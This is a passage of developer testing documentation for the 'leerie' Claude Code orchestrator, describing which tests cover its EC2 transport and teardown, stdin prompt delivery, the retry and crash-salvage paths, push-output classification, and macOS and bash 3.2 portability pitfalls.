`tests/test_ec2_seed_auth.py`, modeled on `tests/test_seed_auth_sh.py` and
reusing `tests/test_ec2_seed_repo.py`'s stubbed-`aws`/stubbed-`ssh` transport
harness (the `aws` stub rewrites `/home/leerie` into the test's `dest` dir;
the `ssh` stub drains `ec2_tar_pipe`'s gzipped-tar-of-`$STAGE` payload into
the same rewritten dest): a `$STAGE` dir containing `.claude/`,
`.claude.json`, and `.gitconfig` round-trips to the instance's home dir with
ownership fixed to `leerie:` (asserted via a `chown_log` sink so the test
observes the real script issuing the call, not just its source text); the
`CLAUDE_CODE_OAUTH_TOKEN` fallback writing a valid single-token
`.credentials.json` when `$STAGE` has none; `plugins/cache` and
`plugins/marketplaces` excluded from the tar (both a positive check that the
exclude list matches `seed-auth.sh`'s original and a check that files outside
those dirs are not swept up); preflight failing closed on missing
`LEERIE_EC2_INSTANCE_ID` / `LEERIE_EC2_SSH_TARGET` / `STAGE` / `aws` on PATH /
credentials-or-token / git identity; git identity written to
`/home/leerie/.gitconfig`; `flyctl` never appearing in the transport log
while `aws`/`ssh` both do; and a stalled transport (the process-group-killing
`_stub_timeout` imported from `tests/test_ec2_transport.py` — the local no-op
passthrough stub would hang for the full sleep) yielding rc 124/137 rather
than hanging, bounded by `LEERIE_SEED_TIMEOUT_S`.

## EC2 instance lifecycle (provision / wait / stop / terminate / teardown)

The EC2 instance lifecycle itself (`scripts/remote/ec2-provision.sh`'s
`provision_instance()`/`wait_for_instance_ready()`/`stop_instance()`/
`terminate_instance()`/`decide_ec2_teardown()`) is covered across two files.
`tests/test_ec2_provision.py` covers the broader surface: instance creation,
the running+ok readiness poll, stop/terminate idempotency on an empty
instance id, and the sidecar writes. `tests/test_ec2_decide_teardown.py` is
the dedicated, deeper pin for `decide_ec2_teardown()`'s
`$LEERIE_REMOTE_EXIT_RC` classification table — the highest-consequence EC2
behavior, mirroring `tests/test_decide_teardown_auto_finalize.py`'s Fly
coverage: each clean-exit rc (0/10/11/75) syncing state via
`_try_fetch_state_for_ec2_teardown` before calling `terminate_instance`; a
sync failure on any clean-exit rc leaving the instance `running` with no
`terminate-instances`/`stop-instances` call ever reaching the `aws` stub's log
(the one-way-ratchet invariant — destroy-then-fetch would make paid-for LLM
work unrecoverable); rc=130/143 taking the detach-banner arm without pausing;
any other non-zero rc stopping (never terminating) the instance and recording
`pause_reason` in the run sidecar; the fetch-before-terminate ordering
independently verified via a hook asserting the instance is still `running`
when `_try_fetch_state_for_ec2_teardown` runs; and `LEERIE_TEARDOWN_DONE`
idempotency surviving a double-fire (INT then EXIT) in both directions even
when `LEERIE_REMOTE_EXIT_RC` is clobbered between the two calls.

## EC2 fetch-branch streamback

The EC2 stream-back counterpart to `fetch-branch.sh` —
`scripts/remote/ec2-fetch-branch.sh`'s `fetch_state_ec2()` — is tested in
`tests/test_ec2_fetch_branch.py`, modeled on `tests/test_fetch_branch_sh.py` +
`tests/test_fetch_branch_leerie_streamback.py` and using
`tests/test_ec2_seed_repo.py`'s stubbed-`aws`/stubbed-`ssh` transport harness
(`ssh` streams the private download helper `_ec2_fetch_ssh`'s raw
remote-command stdout straight back, since `ec2_tar_pipe` itself is
upload-only): a branch committed on the instance round-trips to the host as a
fetchable bundle whose tip matches the instance-side tip; the run-state tar
extracts under `LEERIE_STATE_HOST_DIR` (or `USER_REPO/.leerie` by default)
and `run.json` (its `no_push` included) arrives unchanged, as from
`fetch-branch.sh`; neither the instance's `.leerie/config.toml` nor
its `.leerie/Dockerfile` is streamed back, and a recorded capture is named,
not applied; and both `aws` and `ssh` appear in the transport log while `flyctl`
never does.

## EC2 launch/attach transport

The launch/attach counterpart to `flyctl ssh console` — `scripts/remote/
ec2-ssm.sh`'s `ec2_launch_detached()`/`ec2_attach()` — goes over SSH and is
tested in `tests/test_ec2_ssm.py` against an `ssh` stub that runs the remote
command locally with the caller's stdin attached, as sshd does. That models
the property the transport exists for; the earlier SSM-session stub modeled
a stdin pass-through that a real `AWS-StartInteractiveCommand` session does
not have (on a real instance its pty turned `python3 -` into an interactive
prompt and the session ended at host-stdin EOF), which is how the SSM design
passed every test while being unable to launch. Pinned: launch runs
`sudo -n python3 -` over SSH and prints the payload's output; rc=75 (the
flock-loser smart-resume pivot) comes back natively; a multi-KB payload
arrives intact (the computed result proves every line was read); attach
streams `sudo -n sh -s` output and returns its rc; attach is *not* wrapped
in the seed timeout (a tail is long-lived); both fail closed on an empty
`LEERIE_EC2_INSTANCE_ID` with no ssh call; `--shell` on a live run is an
SSM `AWS-StartInteractiveCommand` session running
`cd /work && exec sudo -n bash -i` with region/profile, and no ssh; the
live-run tail goes over ssh; double-sourcing is idempotent. Also listed in
`tests/test_ec2_bash32_portability.py`'s `_EC2_SCRIPTS` for bash 3.2
sourcing coverage.

`ec2_remote_exec` (ec2-lib.sh) is pinned in `tests/test_ec2_transport.py`
the same way: exact stdout, the remote rc (42), a program on stdin with
quoted/spaced argv reaching `python3 -` intact and returning 75, target
resolution through `describe-instances` when `LEERIE_EC2_SSH_TARGET` names
another instance, a fail-closed error when the instance has no public IP,
no SSM call, `sudo -n bash -c <cmd>` as the elevated form, failure when
sudo is refused, and the seed timeout. The shared fixtures
(`tests/ec2_stub.py`'s `make_ssm_stub_ssh` + `make_remote_exec_stub`) route
`sudo -n bash -c <cmd>` through an `ec2-remote-exec` helper that applies
the instance-path rewrites, so the seed/fetch/kill/accept-blocked tests
drive the same SSH form.

## EC2 launcher dispatch branch (`RUNTIME=ec2`)

The launcher's `RUNTIME=ec2` dispatch branch itself — the seam none of the
above can see, since they test `ec2-lib.sh`/`ec2-provision.sh` standalone
rather than the `leerie` launcher's own dispatch — is covered in
`tests/test_ec2_e2e_provision.py`: the branch is extracted verbatim from the
launcher and run against `tests/ec2_stub.py`'s
resource-tracking `aws` stub. It pins that `require_aws`'s
`sts get-caller-identity` call precedes any `ec2 run-instances` call by call
index (mirroring `tests/test_provision_volume.py`'s ordering discipline), and
that a failing credential probe aborts the launch non-zero, emits the
`aws sso login --profile <p>` hint, and leaves zero tracked instances and
volumes in the stub's state — both with provisioning wired in after the
dispatch block and with the dispatch block alone, so the gate is pinned as
the branch's own contract independent of what runs after it. The module also
defines the shared bash harness (stub-on-PATH + launcher invocation helpers)
that sibling EC2-dispatch test modules import. A dedicated
`test_successful_provision_leaves_exactly_one_instance_and_no_orphaned_volume`
pins the provision-success resource count against the stub's *tracked state*
rather than argv/log line counts: exactly one instance (not zero — a no-op
regression; not two — a double-provision regression, both falsified live
against hand-broken harness variants) and zero tracked volumes, since
`provision_instance()` never calls `create-volume` — root EBS is implicit via
`run-instances` with AWS's own `DeleteOnTermination=true` default (DESIGN §6
"EBS volume lifecycle" case 1) — so any tracked volume on this path would by
construction be an orphan.

## Worker prompt transport (stdin, not argv)

The worker-prompt-over-stdin transport (docs/IMPLEMENTATION.md §3 "User
prompt transport — stdin, not argv" — a single argv element cannot exceed
Linux's `MAX_ARG_STRLEN`, 131,071 bytes, and reconciler/plan_overlap_judge
payloads routinely exceed that on their own, crashing with a raw execve
`OSError: [Errno 7] Argument list too long`) is pinned in
`tests/test_prompt_over_stdin.py`: `build()` emits no positional argument
after `-p` at any payload size, so no argv element it constructs can carry
the prompt (true by construction, not merely measured for one size); a
positional prompt would silently win over stdin with no error, so
`test_no_positional_prompt_after_dash_p` pins the element immediately after
`-p` is always a flag; the retry path (`build(retry_note)`) routes the
concatenated retry text through `stdin_data` too, not argv; `_invoke` passes
`stdin=PIPE` when `stdin_data` is given and `stdin=DEVNULL` otherwise
(direct-cmd callers with no prompt to feed, e.g. the preflight smoke test,
are unaffected); and `test_real_subprocess_150kb_stdin_no_deadlock` spawns a
real `python3` child and feeds it a real 150,063-byte payload over a real OS
pipe via `_invoke`'s concurrent `_feed_stdin` task, proving no deadlock
between the feeder and `_read_stream`/`_drain_stderr` for a payload well over
both a single pipe buffer and the single-argv ceiling this fix routes around.
`tests/test_replay_capture.py` and `tests/test_no_result_event_retry.py` were
updated in the same change to assert against `stdin_data` instead of an argv
element, since both stub `_invoke` to inspect what `claude_p` constructs.

### The stdin-feeder ordering deadline

Routing the prompt over stdin created a **deadline** the argv form never
had, guarded by `tests/test_stdin_feeder_ordering.py`. `claude -p` waits a
hard-coded 3 s for its first stdin byte, then drops its `data` listener, so
a late write is DISCARDED and the worker exits 1 on `Input must be
provided`. leerie made two SYNCHRONOUS broker round-trips between spawn and
first write, each bounded by `_cgroup_request`'s 5 s timeout — a stall
larger than the deadline in front of it. Measured: **218 workers lost,
12.4% of all invocations in the affected runs**, retried up to 4x each
against `max_total_workers`, spanning v0.9.95–v0.16.0. The first fix
(#198: a `create_task` feeder at the spawn plus `to_thread` on both broker
calls) narrowed the window but still depended on the event loop scheduling
the feeder within 3 s, and lost every prompt under bursts of synchronous
work on the loop; #200 replaced the feeder by staging the prompt to a file
that is the child's stdin before it exists (the `to_thread` broker calls
stayed). `test_only_a_staged_file_survives_a_blocked_event_loop` drives
both transports against a blocked loop behaviourally (pipe: lost; file:
delivered) rather than trusting source order, and the remaining tests pin
the staging order, that no writer task exists, that stdin is never a pipe
when a prompt is given, that the broker calls stay off the loop
(`test_cgroup_calls_do_not_block_the_event_loop`), that `gather` awaits no
stdin task, and the staged file's cleanup. One harness
trap: `_invoke_src` strips comments via `tokenize`, not a `#` heuristic (a
`#` inside a string literal would corrupt the result), because the region's
comments name the old feeder, `await` and `_cgroup_enroll` while explaining
the history, and `test_no_writer_task_exists` asserts a name is absent.

## Appended system prompt transport

The appended system prompt (docs/IMPLEMENTATION.md §3 "Appended system
prompt transport — file, with a probe + inline fallback" — the second large
argv element that compounds with the user prompt toward the same
`MAX_ARG_STRLEN` ceiling, worst-case on the overlap judge) is pinned in
`tests/test_append_system_prompt_file.py`:
`_append_system_prompt_file_supported()`'s supported/unsupported
classification (by stderr text — `"unknown option"` means unsupported, since
both outcomes exit non-zero and only the message distinguishes them),
fail-closed behavior on a missing `claude` binary or a probe timeout,
once-per-process memoization (a second call makes no further `claude`
invocation), and its own throwaway probe file being cleaned up; `build()`'s
branch on the probe result (`--append-system-prompt-file <path>` with the
temp file holding `system_prompt` verbatim when supported, the inline
`--append-system-prompt` when not); the temp file being removed once
`claude_p()` returns, on both the success path and an exception path (a
`TerminalAuthFailure` raised from inside the try/finally-wrapped retry loop —
the schema-key drift guard itself runs before the temp file is created, so it
needs no cleanup); and the retry loop reusing the same temp file across both
attempts rather than recreating it, since `system_prompt` is fixed for the
whole `claude_p()` call. `tests/test_replay_capture.py`'s two
system-prompt-plumbing tests (`test_args_match_capture_fields`,
`test_override_system_prompt`) pin the probe to unsupported via monkeypatch
so their argv assertions don't depend on whether the live `claude` CLI on the
test host happens to support the undocumented file flag.

## No-result-event retry

The no-result-event retry (DESIGN §6, `claude -p` exits 0 having streamed a
full session but never emits its terminal `result` event — upstream
anthropics/claude-code #8126/#1920/#74761, unresolved) is pinned in
`tests/test_no_result_event_retry.py`: `_invoke` returns a synthetic
`_leerie_synthetic: "no_result_event"` envelope rather than raising, so
`claude_p`'s 2-attempt loop absorbs it (a raised WorkerError propagated
past that loop and die()d the run non-resumably). The load-bearing test,
`test_synthetic_envelope_is_not_an_auth_or_quota_failure`, extracts the
**real** message from `_invoke`'s source via `ast` rather than a copied
fixture — `_is_auth_or_quota_failure` falls back to text markers on
`result`, so a hand-copied fixture passes while the shipping message
diverts every no-result retry into the tenacity backoff and burns the
whole `auth_retry_max_sec` budget (verified: the copied-fixture version
does **not** fail when the landmine is introduced; the ast-extracted one
does). Controlling leerie's own message is **not sufficient** — the
envelope interpolates the worker's **raw stderr** into `result`, so a
worker whose stderr merely mentions auth/rate-limiting trips the same
markers. Fix: an exemption in `_is_auth_or_quota_failure` for
`_leerie_synthetic` envelopes (the numeric `api_error_status` check still
runs first). `test_worker_stderr_cannot_trip_the_auth_classifier` pins it
against three realistic stderr payloads, and
`test_real_envelopes_still_match_the_text_markers` guards against
over-reaching. A source-coupling guard pins the synthetic return as the
**last** arm of the no-envelope block, since the nonzero-rc arm above it
covers leerie's own deliberate SIGTERM/SIGKILLs, which must never be
retried. `tests/test_warnings_before_die.py` pins that all four judgment
phases (classifier, provision, reconciler, plan_overlap_judge) log their
`_run_checked_loop` warnings **before** `die()`, since `die()` calls
`sys.exit()` and any loop after it is unreachable (falsified live:
reverting one site fails the guard).

### `_run_checked_loop` crash policy

`_run_checked_loop`'s crash policy is pinned in `tests/test_checked_loop.py`:
a `WorkerError` (infrastructure — PID exhaustion, OOM, a killed session) is
**retried** against the same `judgment_check_rounds` budget, because the
re-invocation is a fresh `claude -p` session with a clean PID table — true
for implementers but false for every `_run_checked_loop` caller until the
retry existed. A worker KILLED at its wall-clock ceiling is the same class
and is retried too — `_invoke` raises `subprocess.TimeoutExpired`, not a
`WorkerError` — though bounded to `_TIMEOUT_RETRY_MAX` attempts rather than
the full round budget, since a timeout has already spent its whole ceiling
before it is observed. Any *other* exception is a leerie bug rather than a
flaky worker, so it still abandons the loop immediately (`test_loop_crash_breaks`,
which uses `RuntimeError` precisely to pin that split). Also pinned:
all-rounds-crash still returns `None` so callers' `is None` escalation is
unchanged, the retry is bounded at exactly `max_rounds`, and a crash must
clear `last_res` so a stale earlier result is never returned as the crashed
round's output.

## Unjudged integrator merge on resume

DESIGN §6 *A committed resolution is not a judged one*:
`tests/test_resume_unjudged_integration.py` drives the real `phase_execute`,
`integrate_wave`, `setup-run.sh` / `new-worktree.sh` / `integrate.sh` and the
real integration gate on a wave whose second subtask conflicts, with an
integrator that commits a resolution dropping one side under its own message.
The process is killed inside the integrator before and after its commit, and
after each save until the verdict is recorded and the `integration_unjudged`
marker cleared; every resume must judge the merge, repair the drop, give the
merge its `leerie: integrate <sid>` subject, leave the clean sibling unjudged
and advance the wave. Before the fix the kill after the commit and the kill
after the first save in the window both resumed onto an unjudged merge
("all 2 subtask(s) already settled, skipping"); removing the marker, the
`integrate_wave` resume branch or the `phase_execute` shortcut exclusion each
fails the suite again.

## Wiring-gate repair on resume

DESIGN §5 *A wiring re-check on the fully-merged plan*:
`tests/test_wiring_gate_repair_resume.py` drives the real `_run_phases` and
`phase_wiring_gate` (judge scripted to a repairable `missing_requires`) and
kills after each save from the verdict's first appearance until the repaired
`plan_snapshot` is on disk, plus once inside the re-schedule. Disk holds both
or neither, and every resume reaches `phase_execute` with the repaired wave
order. With the gate saving its own verdict the window is two saves, and the
first resumed past the gate onto the unrepaired snapshot.

## Integrator-crash salvage path

The integrator-crash salvage path (DESIGN §7 *salvage if there is something
to salvage*) is tested in `tests/test_rescue_integrator_work.py` against real
temp git repos left mid-merge. `_rescue_integrator_work` captures a crashed
integrator's in-progress resolution to `refs/leerie/rescue/<run-id>/<sid>/<n>`
(a new ref per rescue, never overwritten: `tests/test_rescue_ref_unique.py`)
before `git merge --abort` destroys it (verified: abort reverts a resolved
file to its pre-merge content, leaving no stash and no reachable object). The
load-bearing pin is `test_rescue_does_not_require_a_merge_commit`: the rescue
must **not** be gated on `check_merge_committed`, because a crashed
integrator typically dies mid-resolution having committed nothing —
`integrator-feat-006` never ran `git commit` while `integrator-feat-005`
did — so a commit-gated rescue declines exactly the case worth saving.
Introducing that gate fails 4 tests. The mechanism: a throwaway
`GIT_INDEX_FILE` seeded from HEAD, because both `git stash push` **and**
`git stash create` refuse a conflicted tree ("Cannot save the current index
state") — an unmerged index is precisely what an integrator crash leaves
behind. Also pinned: untracked files are captured, the real index/worktree
and `MERGE_HEAD` are untouched, the temp index is cleaned up, refs are
namespaced per run+subtask so two crashes cannot clobber each other, and a
tree identical to `HEAD^{tree}` returns `None` rather than a ref naming an
empty diff.

## Remote schema duplication (`collect-subtrees.sh`)

**`scripts/remote/collect-subtrees.sh` embeds a second copy of
`SCHEMAS["integrator"]`** as a single-quoted shell string, because it invokes
`claude -p --json-schema` directly from bash on the remote machine. Its
payload does load the orchestrator module baked into the image, but only
through `scripts/worker-guard.py` for the worker guard (deny rules, notices,
hook, env); the schema is not taken from it, and the duplicated base deny
list is used only when that load fails. **Any edit to that schema must
update both.**
That same direct invocation also puts the script outside the
`--dangerously-force-strict-output` path — it runs only after the
orchestrator (which owns the proxy) has exited, so output there is
schema-validated but not constrained during generation.
`tests/test_collect_subtrees_integrator_schema.py` is the guard: it parses
the `integrator_schema='{...}'` assignment out of the real script and
asserts whole-object equality with the live `SCHEMAS["integrator"]` —
deliberately whole-object rather than a spot-check of the fields that last
drifted, since the next drift will be somewhere else. It exists because the
copy **had already silently drifted in production** (measured 2026-08-03):
it still carried `maxLength` 2000/500 on the confidence fields, values the
live schema had moved off twice since (to 8000/2000, then deleted outright),
so remote integrator runs were validating worker output against a
materially different contract than local ones — invisibly, because nothing
compared the two. A corpus fixture had even named this test file before it
existed; the guard was planned and never landed, which is precisely how the
drift went unnoticed.

## `resume` auto-pick of the newest resumable run

`tests/test_resolve_run_id_autopick.py` covers bare `resume` auto-picking
the newest resumable run (`in-progress`/`paused`/`incomplete`), including
two traps found by running the design against a real 58-run state dir:
`seed-failed` rows carry no `started_at` and sorted to the *top* of a naive
newest-first sort (they are now list-only, never auto-picked), and a
missing `started_at` must never outrank a real timestamp. An explicit run-id
stays exempt from the filter (so `resume <seed-failed-id>` still works) and
an unknown one still fails closed. The `seed-failed` exclusion is a
deliberate behavior change with a UX cost, pinned by
`test_resolve_run_id.py::test_resolve_lone_orphan_is_not_auto_resumed`: bare
`resume` used to auto-pick a *lone* orphan, and now dies instead — a
seed-failed run aborted before `phase_classify` and needs an operator
decision (re-seed vs. kill), since resuming blind can re-trigger the same
seed failure. The die is therefore required to stay actionable (names the
run, its `status=seed-failed`, and the explicit-id escape hatch), because
that escape hatch is the documented recovery path for the 2026-06-04 hangs.
`--report`/`--phase` still auto-pick a lone orphan — they are read-only.
`tests/test_container_entry_run_id.py` covers `container-entry.sh` skipping
its cidfile `--run-id` injection when `resume` is present — a resume
container is a *new* container whose id matches no run on disk, which is
what made bare `resume` die naming an id the user never typed. The
injection block is extracted from the real script at test time (the
`_extract_config_arm` pattern) so it cannot drift.

## The macOS developer surface

CI is `ubuntu-latest`, so it **structurally cannot** catch a macOS-only
break. Three defect shapes have reached `main` this way; each cost a
developer's whole failure list, which is worse than it sounds -- a list
dominated by environment noise trains people to ignore it.

- **A binary macOS does not ship.** `leerie_repo_lock` took the lock with
  `flock(1)` (#296), which macOS has none of: it exited 127 and took every
  `setup-run.sh` with it, so 9 of `tests/test_collect_subtrees_sh.py` failed
  there while CI stayed green. The lock is now `fcntl.flock` on the
  descriptor the shell itself opened, which is what `flock(1)` locks too --
  measured on both kernels: 6 holders x 200 read-modify-write iterations lose
  no update, and a SIGKILLed holder releases identically (the lock survives
  in an inherited child either way, binary or not). Pinned by
  `tests/test_repo_lock_is_portable.py`, whose last case drives the real
  function on a PATH with no `flock` at all. The repo knew the fact already
  (`scripts/remote/lib.sh`'s "mkdir-as-mutex (portable; macOS has no `flock`
  binary)") in a different file, which is the shape to watch for.
- **A path that is a symlink there.** `/tmp` is `private/tmp` on macOS, so
  `_worker_own_dirs` compared an unresolved `_worker_tmp` against
  `os.path.realpath(p)` and never matched: a worker's own temp directory was
  granted nothing. Latent in the image, where `/tmp` is a directory and the
  two spellings are one. A real grant bug, found only because the test ran on
  a Mac (`tests/test_confined_cli_env.py`'s socket case).
- **A `/proc` that is not there.** Both `tests/conftest.py`'s
  `processes_marked` (autouse, so it errored the teardown of every test) and
  `tests/test_commands_keep_default_signals.py`'s probe read `/proc`. Gated
  now; see the `needs_landlock` entry above and
  `_no_process_outlives_its_test`.

`scripts/worktree-lib.sh` and its sourcers are part of this surface: the
collect-subtrees tests drive them under the host's own bash.

### Measuring this surface

Two ways to get a wrong answer about it, both met while gating it (#308,
#310). They are recorded because the counts look authoritative either way.

- **A count means nothing unless the host is idle and the files run one
  selection at a time.** CLAUDE.md's "never run two copies of the suite
  concurrently" gives the magnitude (two overlapping suites measured 78 and
  57 flaky failures); this surface is where it bites hardest, because these
  tests fork real processes and spawn real confined commands. Measured here: a
  widened selection read **98 failed** with a baseline suite still running in
  the background, and a 97-vs-122 before/after comparison was contaminated the
  same way -- both unusable. Re-run one selection at a time on an idle host
  and the files that had looked changed read *identically* on either side
  (`tests/test_build_repo_image.py`: 24 failed, 4 passed before and after;
  `tests/test_blt_memo.py` + `tests/test_capture_deps.py`: 100 passed both).
  Watch the wall-clock as a tell: the same file took 384 s idle and 778 s
  with another suite alongside, and the slow run reported a different count.
  The cheapest check that a count is junk is `pgrep -f pytest` before
  believing it.
- **A `failure` conclusion on the `test` workflow does not imply a failing
  test.** On the 0.44.10 release commit every Python leg reported
  `14111 passed, 161 skipped, 0 failed` with no `FAILED` name anywhere in the
  log, and the step still exited 1 -- on a shutdown-time
  `PytestUnraisableExceptionWarning` (`Exception ignored in
  BaseSubprocessTransport.__del__` -> `RuntimeError: Event loop is closed`),
  raised after the summary was printed. The same exit appears on unrelated
  heads, so it says nothing about any one change. Read CI's summary line
  first, then grep the log for `FAILED`; none means the tests passed, and a
  local count that disagrees is measuring the host, not the code.

Both rules point the same way: compare *sets* of failing test IDs, not totals,
and prefer CI's own summary over re-deriving it locally.

Two further files pin contracts this surface exposed:

- `tests/test_shim_refuses_on_a_libc_without_prctl.py` --
  `install_seccomp`'s docstring has always promised "Raises OSError naming
  the step", but the `prctl` lookup is a `ctypes` attribute access, so on a
  libc without the symbol it raised `AttributeError`, which
  `_confine_or_126`'s `except OSError` does not catch: the shim tracebacked
  and exited 1 instead of writing its refusal and exiting 126, and a caller
  read "no verdict from this run" where the shim meant "I will not run
  this". That silence hid the cause of five failing tests for a whole
  debugging session. The contract is now driven by injection, so it is
  checked on every kernel, including the Linux one where `prctl` exists.
- `tests/test_landlock_gate_wiring.py` -- the gate's own wiring; see the
  `needs_landlock` entry above.

## Bash 3.2 portability (EC2 shell surface)

**The EC2 shell surface must run on bash 3.2** — macOS's `/bin/bash`, and
the shell the EC2 tests actually get (they pin `PATH` to
`{stub_dir}:/usr/bin:/bin` to isolate their stubbed `aws`, which excludes
Homebrew's bash 5). CI is `ubuntu-latest`, so it **structurally cannot**
catch a bash-4-only construct; two of them lived in `ec2-lib.sh` /
`ec2-provision.sh` and showed up only as 33 failing tests on a developer's
Mac. `tests/test_ec2_bash32_portability.py` is the guard: it sources each
EC2 script under a real `/bin/bash` with `set -u` and no
`LEERIE_AWS_*`/`AWS_*` (the default config, which leaves every optional-arg
array empty), **and calls the functions that expand those arrays** —
sourcing alone is not enough, since an unguarded `"${arr[@]}"` sits inside a
function body the shell never evaluates until called (verified: the
source-only version of this test passes with the bug reintroduced). It skips
cleanly on hosts whose `/bin/bash` is ≥ 4.3, so it is a macOS-developer
guard, never a CI flake. Paired with a source-level `local -n` / `declare -n`
ban (namerefs are bash 4.3+; echo the tokens instead — see
`_aws_region_profile_args`). The guard was extended (test-006) to cover every
EC2 launcher arm wired by test-001..test-005: `_EC2_SCRIPTS` gained
`ec2-resume-instance.sh`, `ec2-seed-auth.sh`, and `ec2-fetch-branch.sh` (all
sourced by the launcher's EC2 arms but previously untested here);
`_EXPANSION_CALLSITES` gained `resume_instance`; and a new
`test_ec2_launcher_verb_runs_cleanly_under_bash32` runs the real `leerie`
binary itself (not just `scripts/remote/ec2-*.sh`) under bash 3.2 for
`stop`/`kill`/`accept-blocked` with `LEERIE_AWS_PROFILE`/`LEERIE_AWS_REGION`
unset, since each of those arms builds its own optional-arg array from those
two vars directly in `leerie` before calling `resolve_aws_credentials`. This
surfaced a real, previously unguarded instance of the class: all four call
sites (`accept-blocked`, `stop`, `kill`, and the main `RUNTIME=ec2` dispatch)
expanded their creds-args array as a bare `"${arr[@]}"` instead of
`${arr[@]+"${arr[@]}"}` — fixed in the same change. The nameref ban was
likewise extended to `leerie` itself (`test_no_namerefs_in_launcher`). A
later child added `pytest.param(["accept-integration", ...])`, covering
`accept-integration`'s own `_ai_aws_creds_args` array expansion the same way.

## Host-only tests gated on `jq`

**Host-only tests are gated on `jq`** (`HAS_JQ` in `tests/conftest.py`,
mirroring `HAS_TREESITTER`). Five modules — `test_host_finalize_sh.py`,
`test_decide_teardown_auto_finalize.py`, `test_launcher_finalize_no_work.py`,
`test_launcher_no_push_skips.py`, `test_push_output_capture.py` — source
bash the **host** owns (`scripts/host-finalize.sh`, `provision.sh`'s
`decide_teardown`, the launcher's `finalize`/`no_push` paths) and parse
`run.json` with real `jq`. The harnesses stub `git`/`gh` but not `jq`, so
it's silently inherited from whichever machine runs pytest — passing on a
dev host and CI (both ship jq), failing only inside the leerie image,
which deliberately omits it: host bash uses `jq` (launcher hard-fails at
preflight without it), code *inside* the container uses python3 (per
`scripts/remote/seed-auth.sh`). `gh` **is** in the image for the mirror
reason. **Do not "fix" a skip by adding `jq` to the Dockerfile** — per
DESIGN §6 *Finalization* those scripts can never succeed in-container
anyway (gh auth, ssh-agent, Keychain are host-side); installing jq buys a
green tick, not working code. A `grep jq` does **not** reproduce the gated
list — two of the five never mention jq and fail only because the script
under test shells out to it. A module-level `skipif` does **not**
propagate through an import, so `test_push_output_capture.py` reusing
`test_host_finalize_sh.py`'s runner needs its own.
`tests/test_jq_gate_wiring.py` guards that each of the five both imports
`HAS_JQ` and carries a `skipif` referencing it.

## Push output capture (stdout+stderr split)

**The push's two streams are captured separately, and the obvious fix is the
trap.** `host_finalize` captured the push with `2>&1 >/dev/null` — stderr
only — while git forwards a pre-push hook's stdout to git's own stdout, where
`tsc` and `biome` write their diagnostics (jest and vitest use stderr, which
is why this went unnoticed). Measured: a `push_error` of two pnpm deprecation
warnings for a push whose real cause was 13 lines of `TS2307`, undiagnosable
from leerie's own output, three misdiagnoses, at the end of a $57 run. But
plain `2>&1` is **wrong**, because the captured blob is also the input to
`_host_finalize_is_auth_or_network_push_error`, whose arm matches a
qualified phrase on a `^fatal:`/`^remote:` line — and a hook that refreshes
submodules or runs `git ls-remote` prints exactly that shape on stdout,
flipping a hook failure to "auth/network" and suppressing the `--no-verify`
hint. Measured against the real classifier: **3 of 3** adversarial hook
shapes flip, while real `tsc`/`vitest` output does not. So stderr classifies
and stdout+stderr is displayed, leaving the committed 23-case corpus score
unchanged **by construction** rather than by re-measurement.
`tests/test_push_output_capture.py` pins both halves; its parametrized
`test_git_framed_hook_stdout_does_not_suppress_the_hook_hint` is the
load-bearing one, paired with an anti-vacuity control that a genuine
credential failure on stderr still classifies as auth (else the guard could
pass by disabling the classifier). Falsified live: routing `push_all` into
the classifier fails 4 tests, and the control keeps passing.

### Three further traps in the same change

Three further traps, each caught by a test rather than by review. (1)
`push_error` is a hook's output, and one real recorded `push_error` is
already **104,520 bytes on stderr alone**. Passed to `jq` as one argv
string, a value past `MAX_ARG_STRLEN` (131,072 bytes) means `jq` cannot be
exec'd, and `set -e` aborts `host_finalize` before the diagnostic prints.
The persisted copy is tail-bounded at 32 KiB (printed copy: 4000 bytes);
`test_oversized_push_output_still_writes_the_sidecar` drives ~200 KB
through it. That bound did not keep the argv short: uutils coreutils' `tail
-c` (Ubuntu 26.04, CI's runner image) sometimes returns most of a piped
input, and CI hit E2BIG at that `jq` (run 44408751581). Every value now
reaches `jq` through a file (`--rawfile`, `--slurpfile`), never argv.
Every byte bound is now cut by bash (`_host_finalize_tail_bytes`), never
`tail -c`; the same inexact `tail` failed
`test_persist_bound_is_measured_in_bytes_not_characters` on #416's CI (3.10
and 3.12). `tests/test_finalize_values_never_in_argv.py` pins both
independently of the host's `tail`. It uses a 200 KB value, a `tail` that
returns its whole input on the real push path (the bounds still hold, and
`tail` never runs), and a PR body past `MAX_ARG_STRLEN` through the
end-state refresh. (2) Husky v9 prints its banner on **stdout** (line 20 of
`.husky/_/h` is a bare `echo` with no `>&2`), so the "which hook" naming
grep, reading stderr only, could never match the commonest hook runner in
existence; it now reads stderr plus the hook's stdout. (3) That grep must
NOT read `push_all`, because leerie's own section marker
(`--- pre-push hook output (stdout) ---`) contains "pre-push"/"hook" and
matches *first* — measured, the hint misattributed husky's own banner. A
separate `push_hook_out` variable holds the raw stdout so the grep never
sees leerie's own prose. The test asserts the name is "script", not merely
that "pre-push" appears — a laxer assertion passes against the bug.

## Locale-stripped harness masks a byte-vs-character bug

**A harness that strips the locale makes a byte-vs-character bug
undetectable — the sharpest vacuity trap in the file.** Both push bounds
are `tail -c` (cuts BYTES), while `${#var}` counts CHARACTERS only under a
multibyte locale. `test_host_finalize_sh.py`'s runner builds a minimal env
(no `LANG`/`LC_ALL`), so bash runs in the **C locale, where `${#var}`
counts bytes** and byte-based vs char-based implementations are
*indistinguishable*. The first version of
`test_persist_bound_is_measured_in_bytes_not_characters` passed against the
exact bug it targeted — falsified: 35 passed with the fix reverted. It now
resolves a working multibyte locale first (`_multibyte_locale()` probes
bash's own `${#}`, requiring 2 not 6 for a two-character Japanese string),
passes it through `extra_env`, and **skips loudly** when none exists.
Generalise: for locale-/encoding-/timezone-sensitive behaviour, the
harness's minimal env is a *variable of the experiment*, not scaffolding.

Two further harness traps: the degrade test's `mktemp` stub must fail only
the plain-file form, since stubbing every form aborts at the rebase step's
`mktemp -d` earlier, passing on a path that never reached the push. And the
shared runner decodes with `errors="replace"`, since a byte-anchored
truncation can land mid-character and strict decoding raises
`UnicodeDecodeError` before any assertion runs. (`jq` substitutes U+FFFD
and still writes valid JSON at rc 0, so the byte cut is safe for
`run.json`.)

## Per-subtask delta proxy: the `{test_files}` tier

The per-subtask delta proxy's `{test_files}` tier is covered by
`tests/test_test_files_proxy.py` (51), `tests/test_scoped_proxy_corpus.py`
(5) and `tests/test_scoped_degrade_warning.py` (13). Three lessons
generalise. **(1) A non-test path is an ERROR to pytest, not a no-op** —
`pytest orchestrator/leerie.py` exits 5, `pytest docs/DESIGN.md` exits 4,
